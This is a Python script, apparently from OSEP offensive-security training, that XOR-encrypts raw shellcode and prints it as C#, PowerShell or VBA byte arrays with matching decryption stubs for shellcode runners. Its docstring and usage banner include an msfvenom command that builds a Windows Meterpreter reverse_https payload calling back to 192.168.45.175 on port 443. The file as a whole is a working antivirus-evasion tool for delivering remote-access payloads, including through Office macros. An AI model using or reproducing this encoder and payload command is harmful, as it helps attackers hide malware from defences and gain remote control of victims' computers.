#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                    XOR SHELLCODE ENCODER - OSEP                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Encrypts raw shellcode with XOR for use with C# runners                     ║
╚══════════════════════════════════════════════════════════════════════════════╝

USAGE:
  1. Generate raw shellcode:
     msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.45.175 LPORT=443 -f raw -o payload.bin
  
  2. Encrypt shellcode:
     python3 xor_encoder.py payload.bin 0xfa
  
  3. Copy output into your C# runner
"""

import sys
import os

def xor_encrypt(data: bytes, key: int) -> bytes:
    """XOR encrypt data with single-byte key"""
    return bytes([b ^ key for b in data])

def format_csharp(encrypted: bytes, var_name: str = "encryptedBuf") -> str:
    """Format encrypted bytes as C# byte array"""
    output = []
    output.append(f"// XOR encrypted shellcode")
    output.append(f"// Size: {len(encrypted)} bytes")
    output.append(f"static byte[] {var_name} = new byte[{len(encrypted)}] {{")
    
    # Format in rows of 15 bytes
    for i in range(0, len(encrypted), 15):
        chunk = encrypted[i:i+15]
        hex_values = ','.join([f'0x{b:02x}' for b in chunk])
        
        if i + 15 < len(encrypted):
            output.append(f"    {hex_values},")
        else:
            output.append(f"    {hex_values}")
    
    output.append("};")
    return '\n'.join(output)

def format_powershell(encrypted: bytes, var_name: str = "enc") -> str:
    """Format encrypted bytes as PowerShell byte array"""
    output = []
    output.append(f"# XOR encrypted shellcode")
    output.append(f"# Size: {len(encrypted)} bytes")
    output.append(f"[Byte[]] ${var_name} = @(")
    
    for i in range(0, len(encrypted), 15):
        chunk = encrypted[i:i+15]
        hex_values = ','.join([f'0x{b:02x}' for b in chunk])
        
        if i + 15 < len(encrypted):
            output.append(f"    {hex_values},")
        else:
            output.append(f"    {hex_values}")
    
    output.append(")")
    return '\n'.join(output)

def format_vba(encrypted: bytes, key: int) -> str:
    """Format encrypted bytes as VBA array (decimal format)"""
    output = []
    output.append(f"' XOR encrypted shellcode")
    output.append(f"' XOR Key: {key}")
    output.append(f"' Size: {len(encrypted)} bytes")
    output.append(f"buf = Array(")
    
    # VBA uses decimal, not hex
    for i in range(0, len(encrypted), 50):
        chunk = encrypted[i:i+50]
        dec_values = ', '.join([str(b) for b in chunk])
        
        if i + 50 < len(encrypted):
            output.append(f"{dec_values}, _")
        else:
            output.append(f"{dec_values})")
    
    return '\n'.join(output)

def main():
    if len(sys.argv) < 2:
        print("""
╔══════════════════════════════════════════════════════════════════════════════╗
║                    XOR SHELLCODE ENCODER - OSEP                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Usage:                                                                      ║
║    python3 xor_encoder.py <input_file> [xor_key] [output_format]             ║
║                                                                              ║
║  Arguments:                                                                  ║
║    input_file    - Raw shellcode file (from msfvenom -f raw)                 ║
║    xor_key       - Hex key (default: 0xfa)                                   ║
║    output_format - csharp, powershell, vba, all (default: csharp)            ║
║                                                                              ║
║  Examples:                                                                   ║
║    python3 xor_encoder.py payload.bin                                        ║
║    python3 xor_encoder.py payload.bin 0xfa                                   ║
║    python3 xor_encoder.py payload.bin 0xfa csharp                            ║
║    python3 xor_encoder.py payload.bin 0xfa all                               ║
║                                                                              ║
║  Generate shellcode:                                                         ║
║    msfvenom -p windows/x64/meterpreter/reverse_https \\                       ║
║             LHOST=192.168.45.175 LPORT=443 -f raw -o payload.bin             ║
╚══════════════════════════════════════════════════════════════════════════════╝
""")
        sys.exit(1)
    
    # Parse arguments
    input_file = sys.argv[1]
    key = int(sys.argv[2], 16) if len(sys.argv) > 2 else 0xfa
    output_format = sys.argv[3].lower() if len(sys.argv) > 3 else 'csharp'
    
    # Validate key
    if key < 0 or key > 255:
        print("[-] Error: XOR key must be 0x00-0xff")
        sys.exit(1)
    
    # Read input file
    if not os.path.exists(input_file):
        print(f"[-] Error: File not found: {input_file}")
        sys.exit(1)
    
    with open(input_file, 'rb') as f:
        shellcode = f.read()
    
    print(f"[*] Input file: {input_file}")
    print(f"[*] Shellcode size: {len(shellcode)} bytes")
    print(f"[*] XOR key: 0x{key:02x}")
    print()
    
    # Encrypt
    encrypted = xor_encrypt(shellcode, key)
    
    # Output based on format
    if output_format == 'csharp' or output_format == 'all':
        print("=" * 60)
        print("C# FORMAT:")
        print("=" * 60)
        print(f"private static byte xorKey = 0x{key:02x};")
        print()
        print(format_csharp(encrypted))
        print()
    
    if output_format == 'powershell' or output_format == 'all':
        print("=" * 60)
        print("POWERSHELL FORMAT:")
        print("=" * 60)
        print(f"$xorKey = 0x{key:02x}")
        print()
        print(format_powershell(encrypted))
        print()
    
    if output_format == 'vba' or output_format == 'all':
        print("=" * 60)
        print("VBA FORMAT:")
        print("=" * 60)
        print(format_vba(encrypted, key))
        print()
    
    # Also save to file
    output_file = f"{input_file}.xor"
    with open(output_file, 'wb') as f:
        f.write(encrypted)
    print(f"[+] Encrypted shellcode saved to: {output_file}")
    
    # Print decryption code
    print()
    print("=" * 60)
    print("DECRYPTION CODE:")
    print("=" * 60)
    print("""
C#:
    byte[] DecryptShellcode(byte[] enc, byte key) {
        byte[] dec = new byte[enc.Length];
        for (int i = 0; i < enc.Length; i++)
            dec[i] = (byte)(enc[i] ^ key);
        return dec;
    }

PowerShell:
    $dec = @(); foreach($b in $enc) { $dec += $b -bxor $xorKey }

VBA:
    For i = 0 To UBound(buf)
        buf(i) = buf(i) Xor key
    Next i
""")

if __name__ == "__main__":
    main()
